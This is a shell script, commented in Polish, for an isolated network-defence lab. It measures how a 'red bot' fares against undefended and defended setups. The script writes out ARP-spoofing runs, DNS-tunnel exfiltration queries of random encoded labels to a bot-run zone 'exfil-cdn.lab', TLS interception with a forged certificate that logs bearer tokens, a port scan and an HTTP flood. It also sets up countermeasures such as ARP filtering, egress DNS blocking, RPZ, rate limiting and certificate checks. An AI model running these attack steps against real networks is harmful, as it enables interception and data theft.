# Lab 20/10 Boss: „red bot” generuje sześć klas zdarzeń w izolowanym moście bez wyjścia do internetu. Trzy rundy:
# BASE (tylko ruch legalny), OPEN (bot, bez ochrony), DEF (bot, z ochroną). Mierzony jest skutek, a nie liczba pakietów.
# usr 10.80.0.10 (pracownik), srv 10.80.0.80 (Nginx, DNS, usługi), gw 10.80.0.1, bot 10.80.0.66.
out() { printf '%s\t%s\n' "$1" "$(printf '%s' "$2" | base64 -w0)"; }
apk add -q iproute2 nginx nftables python3 coreutils unbound bind-tools openssl curl tcpdump >/dev/null 2>&1
mkdir -p /w /run/nginx; for f in bot.py sensor.py; do sed 's/\r$//' /lab/$f > /w/$f; done
sed 's/\r$//' /lab5/load.py > /w/load.py; sed 's/\r$//' /lab5/backend.py > /w/backend.py; sed 's/\r$//' /lab4/authns.py > /w/authns.py
ip link add br0 type bridge ageing_time 0; ip link set br0 up
for h in usr:10 srv:80 gw:1 bot:66; do
  n=${h%:*}; ip netns add $n; ip link add v-$n type veth peer name eth0 netns $n
  ip link set v-$n master br0; ip link set v-$n up; ip -n $n link set eth0 up; ip -n $n link set lo up
  ip -n $n addr add 10.80.0.${h#*:}/24 dev eth0
done
X() { ip netns exec "$@"; }
GWMAC=$(X gw cat /sys/class/net/eth0/address); BOTMAC=$(X bot cat /sys/class/net/eth0/address)
X usr sysctl -qw net.ipv4.neigh.eth0.locktime=0

# ---------- usługi ----------
cd /w; openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -days 5 -subj /CN=app.corp.lab -addext subjectAltName=DNS:app.corp.lab -keyout good.key -out good.pem 2>/dev/null
openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -days 5 -subj /CN=app.corp.lab -addext subjectAltName=DNS:app.corp.lab -keyout bad.key -out bad.pem 2>/dev/null
ip netns exec srv python3 /w/backend.py &
ip netns exec bot python3 /w/authns.py 10.80.0.66 /tmp/atk.log &
ip netns exec bot python3 /w/bot.py tls /w/bad.pem /w/bad.key /tmp/tokens.log &
dnsconf() {
cat > /tmp/unbound.conf <<EOF
server:
  interface: 10.80.0.80
  access-control: 10.80.0.0/24 allow
  username: ""
  chroot: ""
  directory: "/tmp"
  pidfile: "/tmp/unbound.pid"
  logfile: "/tmp/unbound.log"
  use-syslog: no
  log-queries: yes
  qname-minimisation: no
  module-config: "respip iterator"
  local-zone: "corp.lab." static
  local-data: "app.corp.lab. A 10.80.0.80"
stub-zone:
  name: "exfil-cdn.lab"
  stub-addr: 10.80.0.66
EOF
if [ $1 = DEF ]; then
printf 'rpz:\n  name: "rpz.lab."\n  zonefile: "/tmp/rpz.zone"\n' >> /tmp/unbound.conf
printf '$ORIGIN rpz.lab.\n$TTL 60\n@ IN SOA localhost. a.localhost. 1 3600 600 86400 60\n@ IN NS localhost.\nexfil-cdn.lab CNAME .\n*.exfil-cdn.lab CNAME .\n' > /tmp/rpz.zone
fi
[ -f /tmp/unbound.pid ] && kill $(cat /tmp/unbound.pid); sleep 1; rm -f /tmp/unbound.log; X srv unbound -c /tmp/unbound.conf; sleep 1; }
ngx() {
L=""; [ $1 = DEF ] && L="limit_req zone=perip burst=10 nodelay;"
cat > /tmp/nginx.conf <<EOF
worker_processes 1; pid /tmp/nginx.pid; error_log /tmp/nginx-error.log;
events { worker_connections 1024; }
http { access_log /tmp/access.log; limit_req_zone \$binary_remote_addr zone=perip:1m rate=10r/s; limit_req_status 429;
  server { listen 80; listen 443 ssl; ssl_certificate /w/good.pem; ssl_certificate_key /w/good.key;
    location = /health { return 200 "ok"; }
    location / { $L proxy_pass http://127.0.0.1:8080; } } }
EOF
[ -f /tmp/nginx.pid ] && kill $(cat /tmp/nginx.pid); sleep 1; : > /tmp/access.log; X srv nginx -c /tmp/nginx.conf; sleep 1; }

legal() { # praca użytkownika: 20 stron, 20 zapytań DNS, 5 × HTTPS, ping bramy
  A=$(X usr python3 /w/load.py good http://10.80.0.80/report 20 0.1)
  D=0; for i in $(seq 20); do [ "$(X usr dig +short +tries=1 +time=1 @10.80.0.80 app.corp.lab)" = 10.80.0.80 ] && D=$((D+1)); done
  T=0; for i in 1 2 3 4 5; do X usr curl -s -m 2 --cacert /w/good.pem --resolve app.corp.lab:443:10.80.0.80 https://app.corp.lab/health >/dev/null && T=$((T+1)); done
  G=0; X usr ping -c1 -W1 10.80.0.1 >/dev/null && G=1
  printf '{"web":%s,"dns":%s,"tls":%s,"gw":%s}' "$A" $D $T $G; }
attack() { # $1 = runda; wynik: ile prób osiągnęło cel
  : > /tmp/atk.log; : > /tmp/tokens.log
  P=0; for i in $(seq 20); do
    ip -n usr neigh replace 10.80.0.1 lladdr $GWMAC dev eth0 nud reachable
    X bot python3 /w/bot.py arp 10.80.0.1 10.80.0.10 $(X usr cat /sys/class/net/eth0/address); sleep 0.1
    ip -n usr neigh show 10.80.0.1 | grep -q "$BOTMAC" && P=$((P+1)); done
  ip -n usr neigh replace 10.80.0.1 lladdr $GWMAC dev eth0 nud reachable
  for i in $(seq 60); do X usr dig +short +tries=1 +time=1 @10.80.0.80 "$(head -c 30 /dev/urandom | base32 -w0 | tr -d = | tr A-Z a-z).exfil-cdn.lab" TXT >/dev/null 2>&1; done
  N=$(grep -c exfil /tmp/atk.log); : > /tmp/atk.log
  for i in $(seq 10); do X usr dig +short +tries=1 +time=1 @10.80.0.66 b$i.exfil-cdn.lab TXT >/dev/null 2>&1; done
  B=$(grep -c exfil /tmp/atk.log)
  F=$(X bot python3 /w/bot.py scan 10.80.0.80)
  O=--insecure; [ $1 = DEF ] && O="--cacert /w/good.pem"
  for i in $(seq 10); do X usr curl -s -m 2 $O --resolve app.corp.lab:443:10.80.0.66 -H "Authorization: Bearer lab" https://app.corp.lab/ >/dev/null 2>&1; done
  K=$(grep -c Bearer /tmp/tokens.log)
  X bot python3 /w/load.py hammer http://10.80.0.80/report 60 30 >/tmp/ham & H=$!; sleep 3
  W=$(X usr python3 /w/load.py good http://10.80.0.80/report 20 0.1); wait $H
  printf '{"arp":%s,"tunnel":%s,"bypass":%s,"scan":%s,"tls":%s,"web":%s,"ham":%s}' $P $N $B "$F" $K "$W" "$(cat /tmp/ham)"; }
round() {
  ip netns exec srv python3 /w/bot.py services $1 & V=$!
  dnsconf $1; ngx $1
  tcpdump -i br0 -U -w /tmp/$1.pcap 2>/dev/null & C=$!; sleep 1
  out LEGAL_$1 "$(legal)"
  [ $1 = BASE ] || out ATT_$1 "$(attack $1)"
  sleep 2; kill $C; wait $C 2>/dev/null
  tcpdump -nn -e -r /tmp/$1.pcap 'arp or (tcp[tcpflags] & (tcp-syn|tcp-ack) == tcp-syn) or (udp dst port 53)' 2>/dev/null > /tmp/$1.txt
  out DET_$1 "$(python3 /w/sensor.py /tmp/$1.txt /tmp/unbound.log /tmp/access.log $GWMAC)"
  kill $V; sleep 1; }
round BASE
round OPEN
# ---------- ochrona: DAI na porcie bota, egress DNS, zapora serwera; RPZ, limit_req i walidacja TLS włącza runda DEF ----------
tc qdisc add dev v-bot clsact
tc filter add dev v-bot ingress prio 1 protocol arp flower arp_sip 10.80.0.66 action pass
tc filter add dev v-bot ingress prio 2 protocol arp matchall action drop
X usr nft 'add table inet e; add chain inet e o { type filter hook output priority 0; }; add rule inet e o ip daddr != 10.80.0.80 meta l4proto { tcp, udp } th dport { 53, 853 } counter drop'
X srv nft 'add table inet f; add chain inet f i { type filter hook input priority 0; policy drop; }; add rule inet f i iif lo accept; add rule inet f i ct state established,related accept; add rule inet f i tcp dport { 80, 443 } accept; add rule inet f i meta l4proto { tcp, udp } th dport 53 accept; add rule inet f i ip protocol icmp accept'
round DEF
out TC "$(tc -s filter show dev v-bot ingress | grep -E 'Sent')"
out NFT "$(X usr nft list ruleset | grep -o "packets [0-9]*")"
out END ok
